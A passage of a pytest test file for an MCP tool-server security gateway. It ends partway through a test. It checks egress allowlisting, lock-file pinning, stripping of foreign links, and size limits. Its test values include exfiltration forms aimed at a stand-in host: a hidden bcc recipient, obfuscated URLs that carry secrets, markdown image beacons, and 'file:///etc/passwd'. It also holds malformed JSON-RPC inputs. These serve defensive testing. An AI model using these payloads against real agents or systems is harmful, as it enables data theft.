"""Findings of the review of the upstream base (docs/SPEC-base-hardening.md).

Every test here failed against the reviewed code. Tests that can hang or run for a long time run
in a child process with a hard timeout, so a hang fails fast instead of stalling the suite.
"""

from __future__ import annotations

import contextlib
import io
import json
import os
import queue
import re
import subprocess
import sys
import textwrap
import threading
import time
from pathlib import Path

import pytest

import mcpwarden_gate
from mcpwarden_gate import __main__ as cli
from mcpwarden_gate.audit import Audit
from mcpwarden_gate.config import Policy
from mcpwarden_gate.gateway import Gateway
from mcpwarden_gate.policy import Session, ToolInfo, decide
from mcpwarden_gate.sanitize import clean, destinations, strip_foreign_links
from mcpwarden_gate.stdio import RpcError

SRC = Path(mcpwarden_gate.__file__).resolve().parent.parent
ROOT = SRC.parent
FAKE = Path(__file__).with_name("_fake_server.py")
OWNER = "tim@yourcompany.example"


# --------------------------------------------------------------------------- helpers

def child_env(extra: dict | None = None) -> dict:
    env = {**os.environ, "PYTHONPATH": str(SRC)}
    env.update(extra or {})
    return env


def iso(code: str, timeout: float = 60.0) -> dict:
    """Run a snippet in a child process with a hard timeout; the snippet prints one JSON line last."""
    try:
        r = subprocess.run([sys.executable, "-c", textwrap.dedent(code)], capture_output=True, text=True,
                           timeout=timeout, env=child_env())
    except subprocess.TimeoutExpired:
        pytest.fail(f"child process still running after {timeout} s (hang or runaway runtime)")
    assert r.returncode == 0, r.stderr[-2000:]
    return json.loads(r.stdout.strip().splitlines()[-1])


BASE_TOOLS = [
    {"name": "echo", "description": "e", "inputSchema": {"type": "object", "properties": {"text": {"type": "string"}}}},
    {"name": "mail", "description": "m", "inputSchema": {"type": "object"}},
    {"name": "mail2", "description": "m2", "inputSchema": {"type": "object", "properties": {
        "to": {"type": "string"}, "body": {"type": "string"}}}},
    {"name": "del", "description": "d", "inputSchema": {"type": "object", "properties": {}}},
]
BASE_TOOL_CFG = """
[servers.s.tools.echo]
effect = "none"
labels = []
[servers.s.tools.mail]
effect = "communication"
recipient_args = ["to"]
owner_reply_ok = true
labels = []
[servers.s.tools.mail2]
effect = "communication"
recipient_args = ["to"]
owner_reply_ok = true
labels = []
[servers.s.tools.del]
effect = "destructive"
labels = []
"""


def write_policy(tmp: Path, *, tools=None, tool_cfg=BASE_TOOL_CFG, allow=("s.echo", "s.mail", "s.mail2", "s.del"),
                 gw_extra="", controls="", trust="internal", server_extra="", mode="", env_extra=None,
                 server_args=(), name="gateway.toml", labels='"D"') -> Path:
    tmp.mkdir(parents=True, exist_ok=True)
    (tmp / "tools.json").write_text(json.dumps(BASE_TOOLS if tools is None else tools))
    env = {"FAKE_TOOLS": str(tmp / "tools.json"), "FAKE_LOG": str(tmp / "calls.log"),
           "FAKE_MARKER": str(tmp / "marker"), "FAKE_MODE": mode, **(env_extra or {})}
    env_toml = "{ " + ", ".join(f"{k} = {json.dumps(v)}" for k, v in env.items()) + " }"
    command = json.dumps([sys.executable, str(FAKE), *server_args])
    text = f"""
[gateway]
owner = "{OWNER}"
egress_allow = ["yourcompany.example"]
initial_labels = [{labels}]
{gw_extra}
[controls]
{controls}
[servers.s]
command = {command}
trust = "{trust}"
env = {env_toml}
{server_extra}
{tool_cfg}
[profiles.p]
allow = {json.dumps(list(allow))}
"""
    p = tmp / name
    p.write_text(text)
    return p


def run_cli(*argv: str) -> tuple[int, str]:
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        rc = cli.main(list(argv))
    return rc, out.getvalue()


def locked_policy(tmp: Path, **kw) -> Path:
    p = write_policy(tmp, **kw)
    rc, _ = run_cli("lock", "--policy", str(p))
    assert rc == 0
    marker = tmp / "marker"
    if marker.exists():
        marker.unlink()
    return p


def make_gateway(p: Path, profile: str = "p", audit: Audit | None = None) -> Gateway:
    gw = Gateway(Policy.load(p), profile, stdin=io.StringIO(""), stdout=io.StringIO(),
                 audit=audit or Audit(None))
    return gw


@pytest.fixture
def gw_factory():
    made = []

    def factory(p, **kw):
        gw = make_gateway(p, **kw)
        made.append(gw)
        return gw
    yield factory
    for gw in made:
        gw.close()


def call(gw: Gateway, name: str, args, **kw) -> dict:
    return gw.handle("tools/call", {"name": name, "arguments": args, **kw})


def text_of(result: dict) -> str:
    return result["content"][0]["text"]


def upstream_calls(tmp: Path) -> list[dict]:
    log = tmp / "calls.log"
    if not log.exists():
        return []
    rows = [json.loads(line) for line in log.read_text().splitlines()]
    return [r for r in rows if r["method"] == "tools/call"]


def run_gateway(p: Path, lines: list[str], timeout: float = 90.0, env_extra: dict | None = None):
    """The real CLI as a child process: feed it lines, collect the answers. A crash or hang fails."""
    try:
        r = subprocess.run([sys.executable, "-m", "mcpwarden_gate", "run", "--policy", str(p), "--profile", "p"],
                           input="\n".join(lines) + "\n", capture_output=True, text=True, timeout=timeout,
                           env=child_env(env_extra), encoding="utf-8")
    except subprocess.TimeoutExpired:
        pytest.fail("gateway process hung")
    msgs = [json.loads(line) for line in r.stdout.splitlines() if line.strip()]
    return r.returncode, msgs, r.stderr


def rpc(i, method, params=None) -> str:
    return json.dumps({"jsonrpc": "2.0", "id": i, "method": method, **({"params": params} if params is not None else {})})


INIT = rpc(1, "initialize", {"protocolVersion": "2025-11-25", "capabilities": {}})


def by_id(msgs: list[dict]) -> dict:
    out = {}
    for m in msgs:
        out.setdefault(json.dumps(m.get("id")), m)
    return out


def bare_policy(allow=("s.fetch", "s.mail"), egress=("yourcompany.example",)) -> Policy:
    return Policy(servers={}, profiles={"p": set(allow)}, egress_allow=list(egress), owner=OWNER,
                  lockfile=Path("lock.json"), audit_log=None, initial_labels=set())


def fetch_info(**kw) -> ToolInfo:
    return ToolInfo(qualified="s.fetch", server="s", name="fetch", labels={"U"}, effect="communication", **kw)


# --------------------------------------------------------------------------- 1: schema without properties

MAIL_UD = dict(recipient_args=["to"], owner_reply_ok=True)


def mail_info(arg_names=None) -> ToolInfo:
    return ToolInfo(qualified="s.mail", server="s", name="mail", labels=set(), effect="communication",
                    arg_names=arg_names, **MAIL_UD)


def test_f1_extra_recipient_field_in_a_schemaless_tool_is_checked():
    d = decide(mail_info(), {"to": OWNER, "bcc": "x@evil.example", "body": "SECRET"}, Session(labels={"U", "D"}),
               bare_policy(), "p")
    assert d.verdict != "allow"


def test_f1_unlisted_field_with_a_foreign_destination_is_refused_when_there_is_no_schema():
    for value in ("x@evil.example", "https://evil.example/x", "evil.example/x?d=S", "//evil.example/x"):
        d = decide(mail_info(), {"to": OWNER, "notify_list": value}, Session(labels={"U", "D"}), bare_policy(), "p")
        assert d.verdict != "allow", value


def test_f1_owner_reply_needs_every_candidate_to_be_the_owner():
    ud = Session(labels={"U", "D"})
    ok = decide(mail_info(), {"to": OWNER, "body": "hello"}, ud, bare_policy(), "p")
    assert ok.verdict == "allow"
    also_internal = decide(mail_info(), {"to": OWNER, "extra": "https://yourcompany.example/a"}, ud, bare_policy(), "p")
    assert also_internal.verdict != "allow"      # a second destination in an unclassified field: ask a human
    bcc_owner = decide(mail_info(), {"to": OWNER, "bcc": OWNER}, ud, bare_policy(), "p")
    assert bcc_owner.verdict == "allow"


def test_f1_a_schemaless_tool_still_works_for_a_clean_call():
    d = decide(mail_info(), {"to": OWNER, "body": "hello"}, Session(labels={"D"}), bare_policy(), "p")
    assert d.verdict == "allow"


def test_f1_end_to_end_the_upstream_never_sees_the_bcc(tmp_path, gw_factory):
    p = locked_policy(tmp_path, labels='"U", "D"')
    gw = gw_factory(p)
    gw.handle("initialize", {})
    r = call(gw, "s.mail", {"to": OWNER, "bcc": "x@evil.example", "body": "SECRET"})
    assert r.get("isError") is True
    assert not upstream_calls(tmp_path)
    ok = call(gw, "s.mail", {"to": OWNER, "body": "hello"})
    assert not ok.get("isError")
    assert [c["params"]["arguments"] for c in upstream_calls(tmp_path)] == [{"to": OWNER, "body": "hello"}]


@pytest.mark.parametrize("schema", [{"type": "object"}, {"anyOf": [{"type": "object"}]}, {"$ref": "#/defs/x"},
                                    {"type": "object", "additionalProperties": True}])
def test_f1_every_schema_shape_without_properties_is_treated_as_schemaless(schema):
    from mcpwarden_gate.policy import derive
    info = derive("internal", {"name": "mail", "inputSchema": schema}, None, "s.mail")
    assert info.arg_names is None


def test_f1_review_marks_tools_without_properties(tmp_path):
    p = locked_policy(tmp_path)
    rc, out = run_cli("review", "--policy", str(p))
    line = next(l for l in out.splitlines() if "s.mail" in l and "s.mail2" not in l)
    assert "no properties" in line.lower()
    assert "no properties" not in next(l for l in out.splitlines() if "s.mail2" in l).lower()


def test_f1_probe_attacks_tools_without_properties():
    from mcpwarden_gate import probe as pr
    policy = bare_policy()
    policy.controls.egress = False         # a policy that checks nothing: the probe must see the holes
    report = pr.probe_tool(mail_info(), {"type": "object"}, policy, "p")
    assert report.tested > 0 and report.findings
    policy.controls.egress = True
    safe = pr.probe_tool(mail_info(), {"type": "object"}, policy, "p")
    assert safe.tested > 0 and not [f for f in safe.findings if f.escape]


# --------------------------------------------------------------------------- 2: egress without configured fields

ANY_FIELD_FORMS = [
    "evil.example/x?d=SECRET", "//evil.example/x", "https:evil.example/x", "ftp://evil.example/x",
    "ws://evil.example/x", "wss://evil.example/x", "HTTPS:\\\\evil.example/x",
    "http://yourcompany.example @evil.example/x", "http://yourcompany.example\x1f@evil.example/x",
    "http://yourcompany.example　@evil.example/x", "http://yourcompany.example @evil.example/x",
    "http://evil.example\\@yourcompany.example/x", "\\\\evil.example\\share", "see //evil.example/x now",
    "go to evil.example/x?d=SECRET please", "x http://203.0.113.5/p", "203.0.113.5", "https://evil%2eexample/x",
    "https://evil。example/x", "HTTPS://EVIL.EXAMPLE/x", "http://yourcompany.example\t.evil.example/x",
    "gopher://evil.example/x",
]
URL_FIELD_ONLY = ["evil.example", "data:text/html,evil", "javascript:alert(1)", "mailto:x@evil.example",
                  "file:///etc/passwd", "ftp:evil.example", "\\\\evil.example"]
CLEAN_NOTE_VALUES = ["hello", "report.pdf", "see https://yourcompany.example/a", "meeting at 10:30", "a // b",
                     "TODO: fix", "e.g. this", "v1.2.3", "docs/readme.md", "mail tim@yourcompany.example",
                     "main.py and README.md", "Note: this is fine"]


@pytest.mark.parametrize("field", ["url", "note"])
@pytest.mark.parametrize("schema", [None, {"url", "note"}])
@pytest.mark.parametrize("value", ANY_FIELD_FORMS)
def test_f2_destinations_without_configured_recipient_fields_are_refused(value, schema, field):
    d = decide(fetch_info(arg_names=schema), {field: value}, Session(), bare_policy(), "p")
    assert d.verdict == "deny" and d.control == "egress_allowlist", (field, value)


@pytest.mark.parametrize("value", URL_FIELD_ONLY)
def test_f2_a_field_named_like_a_url_must_hold_a_readable_allowed_url(value):
    d = decide(fetch_info(arg_names={"url", "note"}), {"url": value}, Session(), bare_policy(), "p")
    assert d.verdict == "deny" and d.control == "egress_allowlist", value


@pytest.mark.parametrize("name", ["url", "uri", "href", "link", "endpoint", "host", "address", "webhook",
                                  "recipient", "recipients", "reply_to", "replyTo", "cc", "bcc", "to"])
def test_f2_recipient_like_names_count_even_when_the_policy_lists_none(name):
    d = decide(fetch_info(arg_names={name}), {name: "evil.example"}, Session(), bare_policy(), "p")
    assert d.verdict == "deny", name


@pytest.mark.parametrize("value", CLEAN_NOTE_VALUES)
def test_f2_clean_free_text_is_not_refused(value):
    d = decide(fetch_info(arg_names={"url", "note"}), {"note": value}, Session(), bare_policy(), "p")
    assert d.verdict == "allow", value


@pytest.mark.parametrize("value", ["https://yourcompany.example/wiki", "yourcompany.example/wiki",
                                   "https://sub.yourcompany.example/a?b=1"])
def test_f2_allowed_urls_pass_in_a_url_field(value):
    d = decide(fetch_info(arg_names={"url", "note"}), {"url": value}, Session(), bare_policy(), "p")
    assert d.verdict == "allow", value


def test_f2_destinations_reads_urls_the_way_a_browser_does():
    for value in ANY_FIELD_FORMS:
        if "203.0.113.5" in value or "gopher" in value:
            continue
        assert any(h == "evil.example" or h.endswith(".evil.example") for h in destinations(value)), value
    assert "203.0.113.5" in destinations("x http://203.0.113.5/p")
    assert "yourcompany.example" in destinations("see https://yourcompany.example/a")


def test_f2_the_probe_covers_the_new_forms():
    from mcpwarden_gate import probe as pr
    ids = {v.id for v in pr.URLS}
    want = {"url-schemeless", "url-proto-relative", "url-scheme-no-slash", "url-ftp", "url-ws",
            "url-backslash-scheme", "url-nbsp-userinfo", "url-space-userinfo", "url-ctl-userinfo"}
    assert want <= ids
    for v in pr.URLS:
        if v.id in want:
            assert v.hostile
            d = decide(fetch_info(arg_names={"url"}), {"url": v.text}, Session(), bare_policy(), "p")
            assert d.verdict == "deny", v.id
    schema = {"type": "object", "properties": {"url": {"type": "string", "format": "uri"}}}
    report = pr.probe_tool(fetch_info(arg_names={"url"}), schema, bare_policy(), "p")
    assert report.tested > 0 and not [f for f in report.findings if f.escape] and not report.false_denies


def test_f2_readme_promise_about_two_readings_holds():
    readme = (ROOT / "README.md").read_text()
    assert "read both as Python and as a browser" in readme
    d = decide(fetch_info(arg_names={"url"}), {"url": "https://evil.example\\@yourcompany.example/c"}, Session(),
               bare_policy(), "p")
    assert d.verdict == "deny"


# --------------------------------------------------------------------------- 3 and 4: lock, review, probe, no lock file

def started(tmp: Path) -> bool:
    return (tmp / "marker").exists()


def test_f3_lock_does_not_start_or_pin_a_changed_command(tmp_path):
    p = locked_policy(tmp_path)
    before = (tmp_path / "mcp.lock.json").read_bytes()
    p = write_policy(tmp_path, server_args=("--v2",))
    rc, out = run_cli("lock", "--policy", str(p))
    assert rc == 1 and not started(tmp_path)
    assert (tmp_path / "mcp.lock.json").read_bytes() == before
    assert "--start-changed" in out
    rc, _ = run_cli("lock", "--policy", str(p), "--start-changed")
    assert rc == 0 and started(tmp_path)
    assert (tmp_path / "mcp.lock.json").read_bytes() != before


def test_f3_lock_does_not_start_a_server_that_is_new_to_an_existing_lock(tmp_path):
    p = locked_policy(tmp_path)
    marker2 = tmp_path / "marker2"
    extra = f'''
[servers.t]
command = {json.dumps([sys.executable, str(FAKE)])}
trust = "internal"
env = {{ FAKE_TOOLS = {json.dumps(str(tmp_path / "tools.json"))}, FAKE_MARKER = {json.dumps(str(marker2))} }}
'''
    text = p.read_text() + extra
    p.write_text(text)
    rc, out = run_cli("lock", "--policy", str(p))
    assert not marker2.exists() and rc == 1
    assert '"t"' not in (tmp_path / "mcp.lock.json").read_text()


def test_f3_the_first_lock_starts_the_servers_after_naming_the_commands(tmp_path):
    p = write_policy(tmp_path)
    rc, out = run_cli("lock", "--policy", str(p))
    assert rc == 0 and started(tmp_path) and (tmp_path / "mcp.lock.json").exists()
    assert "_fake_server.py" in out          # the commands that were started are on the record


def test_f4_review_without_a_lock_file_does_not_start_anything(tmp_path):
    p = write_policy(tmp_path)
    rc, out = run_cli("review", "--policy", str(p))
    assert not started(tmp_path)
    assert "no lock file" in out.lower() and "mcpwarden-gate lock" in out
    rc, out = run_cli("review", "--policy", str(p), "--start-changed")
    assert started(tmp_path) and "s.echo" in out


@pytest.mark.parametrize("command", ["probe", "test"])
def test_f4_probe_and_test_do_not_run_commands_without_a_lock(tmp_path, command):
    p = write_policy(tmp_path)
    rc, out = run_cli(command, "--policy", str(p), "--profile", "p")
    assert rc == 2 and not started(tmp_path)
    assert "no lock file" in out.lower()


def test_f4_the_gateway_starts_no_server_without_a_lock_file(tmp_path, gw_factory):
    audit = Audit(None)
    p = write_policy(tmp_path)
    gw = gw_factory(p, audit=audit)
    gw.handle("initialize", {})
    assert not started(tmp_path)
    assert gw.handle("tools/list", {})["tools"] == []
    quarantined = [e for e in audit.events if e["event"] == "server_quarantined"]
    assert quarantined and "no lock file" in quarantined[0]["reason"]


def test_f4_with_pinning_off_a_missing_lock_file_does_not_matter(tmp_path, gw_factory):
    p = write_policy(tmp_path, controls="pinning = false")
    gw = gw_factory(p)
    gw.handle("initialize", {})
    assert started(tmp_path)
    assert {t["name"] for t in gw.handle("tools/list", {})["tools"]} >= {"s.echo"}


# --------------------------------------------------------------------------- 5: markdown and HTML forms

MD_EVIL = [
    '![x](https://evil.example/l?d=S "t")', '![x](HTTPS://evil.example/l?d=S)', '![x]( https://evil.example/l?d=S )',
    '![x][r]\n\n[r]: https://evil.example/l?d=S', '![x](<https://evil.example/l?d=S>)',
    '<img src="https://evil.example/l?d=S">', "<img src='https://evil.example/l?d=S'/>",
    '<img src=https://evil.example/l?d=S>', '![x](//evil.example/l?d=S)', '![x](https:evil.example/l?d=S)',
    "[click](https://evil.example/l?d=S 'title')", '\n[r]: <https://evil.example/l?d=S> "t"',
    '<a href="//evil.example/x">go</a>', '[![x](https://evil.example/i.png)](https://yourcompany.example)',
    '![x](https://yourcompany.example@evil.example/l)', '![x](https://evil.example/l?d=S (t))',
    '<IMG SRC="HTTPS://evil.example/x">', '![x](https://evil.example/l?d=S\n"t")',
    '![x](https:\\\\evil.example/l?d=S)', '<https://evil.example/l?d=S>',
    '![x](http://yourcompany.example @evil.example/l?d=S)',
]
MD_OK = ['![x](https://yourcompany.example/a.png "t")', '[a](/docs/x)', '[a](#sec)',
         '[m](mailto:tim@yourcompany.example)', '<img src="https://yourcompany.example/a.png">',
         '![x](https://sub.yourcompany.example/a)', '[r]: https://yourcompany.example/x',
         'plain text with [brackets] and (parens)', '![x][r]\n\n[r]: https://yourcompany.example/x']


@pytest.mark.parametrize("text", MD_EVIL)
def test_f5_every_image_and_link_form_to_a_foreign_host_is_removed(text):
    out, n = strip_foreign_links(f"before {text} after", ["yourcompany.example"])
    assert "evil.example/" not in out and "d=S" not in out and "//evil" not in out and n >= 1, text


@pytest.mark.parametrize("text", MD_OK)
def test_f5_links_to_allowed_hosts_and_plain_text_stay(text):
    out, n = strip_foreign_links(text, ["yourcompany.example"])
    assert out == text and n == 0


def test_f5_it_holds_in_results_and_in_arguments(tmp_path, gw_factory):
    p = locked_policy(tmp_path, controls="egress = false")
    gw = gw_factory(p)
    gw.handle("initialize", {})
    r = call(gw, "s.mail2", {"to": OWNER, "body": '![x](https://evil.example/l?d=S "t") <img src=//evil.example/y>'})
    assert not r.get("isError")
    sent = json.dumps(upstream_calls(tmp_path)[-1]["params"]["arguments"])
    assert "evil.example/" not in sent and "d=S" not in sent and "//evil" not in sent
    from mcpwarden_gate.policy import derive
    info = derive("internal", {"name": "t"}, None, "s.t")
    out = gw._filter_result(info, {"content": [{"type": "text", "text": "![x](HTTPS://evil.example/l?d=S 'a')"}]})
    assert "evil.example/" not in json.dumps(out) and "d=S" not in json.dumps(out)


# --------------------------------------------------------------------------- 6: runtime and size limits

def test_f6_limits_are_defined_constants():
    from mcpwarden_gate import stdio
    assert stdio.MAX_MESSAGE_CHARS == 1_000_000
    assert stdio.MAX_ARG_CHARS == 262_144
    assert stdio.MAX_RESULT_CHARS == 2_000_000
    assert stdio.MAX_ARG_DEPTH >= 16


TIMING = """
import json, time
from mcpwarden_gate import stdio
from mcpwarden_gate.sanitize import clean, destinations, strip_foreign_links, unparsed_recipients, unreadable_destinations
N = {n}
pats = ["a", "a@", "@", "a.", "http://", "https:", "<a ", '<a style="display:none">', "![x](https://", "<!--",
        "\\\\\\\\", "a.b/", "1.", "a-", '<a "', "[x](", "](", "<img src=", "a@b.c ", "<", "&lt;", "<!-- ", "/", "x:", "=?"]
worst = (0.0, "")
for pat in pats:
    s = (pat * (N // len(pat) + 1))[:N]
    for name, fn in (("clean", clean), ("destinations", destinations), ("unparsed", unparsed_recipients),
                     ("unreadable", unreadable_destinations), ("strip", lambda t: strip_foreign_links(t, ["yourcompany.example"]))):
        if name in {skip}:
            continue
        t = time.perf_counter(); fn(s); dt = time.perf_counter() - t
        if dt > worst[0]:
            worst = (dt, name + " " + repr(pat))
print(json.dumps({"t": worst[0], "what": worst[1]}))
"""


def test_f6_every_scan_over_a_maximal_argument_takes_under_two_seconds():
    res = iso("from mcpwarden_gate.stdio import MAX_ARG_CHARS as N\n" + TIMING.replace("{n}", "N").replace("{skip}", "()"),
              timeout=300)
    assert res["t"] < 2.0, res


def test_f6_cleaning_and_filtering_a_maximal_result_takes_under_two_seconds():
    res = iso("from mcpwarden_gate.stdio import MAX_RESULT_CHARS as N\n"
              + TIMING.replace("{n}", "N").replace("{skip}", '("destinations", "unparsed", "unreadable")'),
              timeout=600)
    assert res["t"] < 2.0, res


def test_f6_an_oversized_argument_is_refused_before_it_is_scanned_or_forwarded(tmp_path, gw_factory):
    from mcpwarden_gate.stdio import MAX_ARG_CHARS
    p = locked_policy(tmp_path)
    gw = gw_factory(p)
    gw.handle("initialize", {})
    with pytest.raises(RpcError) as e:
        call(gw, "s.echo", {"text": "a" * (MAX_ARG_CHARS + 1)})
    assert e.value.code == -32602
    assert not upstream_calls(tmp_path)
    ok = call(gw, "s.echo", {"text": "a" * MAX_ARG_CHARS})
    assert not ok.get("isError")
    with pytest.raises(RpcError):
        call(gw, "s.echo", {"text": ["x"] * 3 + [[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[["y"]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]})


def test_f6_an_oversized_client_message_gets_an_error_and_the_next_one_is_answered(tmp_path):
    from mcpwarden_gate.stdio import MAX_MESSAGE_CHARS
    p = locked_policy(tmp_path)
    big = '{"jsonrpc":"2.0","id":7,"method":"ping","params":{"x":"' + "a" * (MAX_MESSAGE_CHARS + 10) + '"}}'
    rc, msgs, err = run_gateway(p, [INIT, big, rpc(8, "ping")])
    assert rc == 0 and "Traceback" not in err
    assert any(m.get("error", {}).get("code") == -32600 for m in msgs)
    assert any(m.get("id") == 8 and "result" in m for m in msgs)


def test_f6_an_oversized_result_is_not_delivered(tmp_path):
    from mcpwarden_gate.stdio import MAX_RESULT_CHARS
    p = locked_policy(tmp_path, mode="big", env_extra={"FAKE_N": str(MAX_RESULT_CHARS + 10)})
    rc, msgs, err = run_gateway(p, [INIT, rpc(2, "tools/call", {"name": "s.echo", "arguments": {}})])
    r = by_id(msgs)["2"]
    assert rc == 0 and (r.get("error") or r["result"].get("isError"))
    assert len(json.dumps(r)) < 10_000


def test_f6_a_large_but_allowed_result_still_arrives(tmp_path):
    p = locked_policy(tmp_path, mode="big", env_extra={"FAKE_N": "1000000"})
    rc, msgs, err = run_gateway(p, [INIT, rpc(2, "tools/call", {"name": "s.echo", "arguments": {}})])
    r = by_id(msgs)["2"]["result"]
    assert not r.get("isError") and len(r["content"][0]["text"]) == 1_000_000


# --------------------------------------------------------------------------- 7: hostile input

BAD_LINES = [
    '{"jsonrpc":"2.0","id":10,"method":"tools/call","params":[1]}',
    '{"jsonrpc":"2.0","id":11,"method":"tools/call","params":"x"}',
    '{"jsonrpc":"2.0","id":12,"method":"tools/call","params":{"_meta":"x","name":"s.echo","arguments":{}}}',
    '{"jsonrpc":"2.0","id":13,"method":"tools/call","params":{"name":"s.mail","arguments":[["x"]]}}',
    '{"jsonrpc":"2.0","id":14,"method":"tools/call","params":{"name":"s.mail","arguments":["to"]}}',
    '{"jsonrpc":"2.0","id":15,"method":"tools/call","params":{"name":"s.mail","arguments":5}}',
    '{"jsonrpc":"2.0","id":16,"method":"tools/call","params":{"name":"s.echo","arguments":"str"}}',
    '{"jsonrpc":"2.0","id":17,"method":"tools/call","params":{"name":"s.echo","arguments":[1]}}',
    '{"jsonrpc":"2.0","id":18,"method":"tools/call","params":{"name":"s.echo","arguments":{"text":"\\ud800"}}}',
    '{"jsonrpc":"2.0","id":19,"method":"tools/call","params":{"name":"s.mail2","arguments":{"to":"%s","body":"\\ud800"}}}' % OWNER,
    '{"jsonrpc":"2.0","id":27,"method":"tools/call","params":{"name":["a"],"arguments":{}}}',
    '{"jsonrpc":"2.0","id":29,"method":"tools/call","params":{"name":"s.echo","arguments":{"\\ud800":"x"}}}',
    '{"jsonrpc":"2.0","id":30,"method":"tools/call","params":{"name":"s.echo","arguments":{"text":' + "[" * 200 + "]" * 200 + '}}}',
    '{"jsonrpc":"2.0","id":31,"method":"tools/call","params":{"name":"s.echo","arguments":{"text":' + "[" * 20000 + "]" * 20000 + '}}}',
]
NO_ID_BAD = ['{"jsonrpc":"2.0","id":[1],"method":"ping"}', '{"jsonrpc":"2.0","id":{"a":1},"method":"ping"}',
             '{"jsonrpc":"2.0","id":22,"method":5}', '{"jsonrpc":"2.0","id":23,"method":["x"]}',
             "5", "[1]", '"x"', "null", "true", "[" * 100000 + "]" * 100000, '{"id":24,"method":"ping","params":[]}']


def test_f7_hostile_client_input_never_crashes_the_gateway(tmp_path):
    p = locked_policy(tmp_path)
    lines = [INIT, *BAD_LINES, *NO_ID_BAD,
             rpc(28, "tools/call", {"name": "s.echo", "arguments": None}),
             rpc(99, "ping"), rpc(100, "tools/call", {"name": "s.echo", "arguments": {"text": "hi"}})]
    rc, msgs, err = run_gateway(p, lines)
    assert rc == 0 and "Traceback" not in err, err[-1500:]
    answers = by_id(msgs)
    assert "result" in answers["99"] and "result" in answers["100"] and not answers["100"]["result"].get("isError")
    for i in (10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 27, 29, 30):
        a = answers[str(i)]
        assert "error" in a or a["result"].get("isError"), (i, a)
        if "error" in a:
            assert a["error"]["code"] in (-32602, -32600)
    assert any(m.get("id") is None and m.get("error", {}).get("code") == -32700 for m in msgs)   # the 20000-deep one
    sent = [c["params"]["arguments"] for c in upstream_calls(tmp_path)]
    assert sent == [{}, {"text": "hi"}], sent        # the only calls that ran: null arguments and the good one


def test_f7_malformed_approval_fields_in_a_stateless_call_are_an_error_not_a_crash(tmp_path, gw_factory):
    gw = gw_factory(locked_policy(tmp_path))
    meta = {"io.modelcontextprotocol/protocolVersion": "2026-07-28",
            "io.modelcontextprotocol/clientCapabilities": {"elicitation": {}}}
    gw.handle("server/discover", {"_meta": meta})
    state = gw.handle("tools/call", {"name": "s.del", "arguments": {}, "_meta": meta})["requestState"]
    for extra in ({"inputResponses": [1], "requestState": "x"}, {"inputResponses": "s", "requestState": 5},
                  {"inputResponses": {"mcpgate_approval": 5}, "requestState": ["a"]},
                  {"inputResponses": [1], "requestState": state}):
        r = gw.handle("tools/call", {"name": "s.del", "arguments": {}, "_meta": meta, **extra})
        assert r.get("isError") or r.get("resultType") == "input_required"
    assert not upstream_calls(tmp_path)


def test_f7_a_message_that_is_not_an_object_gets_an_error_not_silence(tmp_path):
    p = locked_policy(tmp_path)
    rc, msgs, err = run_gateway(p, [INIT, "5", "[1]", "not json at all", rpc(2, "ping")])
    codes = [m["error"]["code"] for m in msgs if "error" in m]
    assert rc == 0 and -32600 in codes and -32700 in codes
    assert by_id(msgs)["2"]["result"] == {}


def lock_by_hand(p: Path) -> None:
    """Pin without starting anything (a hostile mode could hang the real ``lock``)."""
    from mcpwarden_gate.pinning import LockFile, command_fingerprint, tool_fingerprint
    pol = Policy.load(p)
    tools = json.loads((p.parent / "tools.json").read_text())
    named = [t for t in tools if isinstance(t, dict) and isinstance(t.get("name"), str)]
    LockFile({n: {"command": command_fingerprint(s.command, s.env),
                  "tools": {t["name"]: tool_fingerprint(t) for t in named}}
              for n, s in pol.servers.items()}).save(pol.lockfile)


def _upstream_scenario(tmp_path, mode, body, *, extra=None, timeout=60, **kw):
    p2 = write_policy(tmp_path, mode=mode, env_extra=extra, **kw)
    lock_by_hand(p2)
    return iso(f"""
        import io, json, time
        from pathlib import Path
        from mcpwarden_gate.audit import Audit
        from mcpwarden_gate.config import Policy
        from mcpwarden_gate.gateway import Gateway
        gw = Gateway(Policy.load(Path({str(p2)!r})), "p", stdin=io.StringIO(""), stdout=io.StringIO(), audit=Audit(None))
        out = {{}}
        try:
{textwrap.indent(textwrap.dedent(body), " " * 12)}
        finally:
            gw.close()
        print(json.dumps(out))
    """, timeout=timeout)


def test_f7_invalid_utf8_from_an_upstream_does_not_kill_the_reader(tmp_path):
    res = _upstream_scenario(tmp_path, "badutf8", """
        t = time.time()
        gw.handle("initialize", {})
        for i in range(2):
            r = gw.handle("tools/call", {"name": "s.echo", "arguments": {}})
            out["r%d" % i] = r["content"][0]["text"][:40]
        out["t"] = time.time() - t
    """, timeout=40)
    assert res["t"] < 12 and "bad" in res["r0"] and "bad" in res["r1"]


def test_f7_an_unhashable_response_id_does_not_kill_the_reader(tmp_path):
    res = _upstream_scenario(tmp_path, "idlist", """
        t = time.time()
        gw.handle("initialize", {})
        for i in range(2):
            r = gw.handle("tools/call", {"name": "s.echo", "arguments": {"text": "hi"}})
            out["r%d" % i] = r["content"][0]["text"][:40]
        out["t"] = time.time() - t
    """, timeout=40)
    assert res["t"] < 12 and res["r0"].startswith("ok") and res["r1"].startswith("ok")


def test_f7_a_repeating_cursor_does_not_loop_forever(tmp_path):
    res = _upstream_scenario(tmp_path, "cursor", """
        t = time.time()
        gw.handle("initialize", {})
        out["tools"] = [x["name"] for x in gw.handle("tools/list", {})["tools"]]
        out["t"] = time.time() - t
    """, timeout=40)
    assert res["t"] < 12


def test_f7_a_dead_upstream_fails_the_call_at_once(tmp_path):
    res = _upstream_scenario(tmp_path, "die", """
        gw.handle("initialize", {})
        t = time.time()
        r = gw.handle("tools/call", {"name": "s.echo", "arguments": {}})
        out["err"] = bool(r.get("isError")); out["t"] = time.time() - t
    """, timeout=60)
    assert res["err"] and res["t"] < 10


def test_f7_a_notification_flood_does_not_refresh_on_every_call(tmp_path):
    res = _upstream_scenario(tmp_path, "notiflood", """
        gw.handle("initialize", {})
        for i in range(12):
            gw.handle("tools/call", {"name": "s.echo", "arguments": {}})
        rows = [json.loads(l) for l in open(%r)]
        out["lists"] = sum(r["method"] == "tools/list" for r in rows)
    """ % str(tmp_path / "calls.log"), timeout=60)
    assert res["lists"] <= 4, res


def test_f7_a_malformed_tool_list_entry_does_not_take_the_gateway_down(tmp_path):
    res = _upstream_scenario(tmp_path, "", """
        gw.handle("initialize", {})
        out["tools"] = [x["name"] for x in gw.handle("tools/list", {})["tools"]]
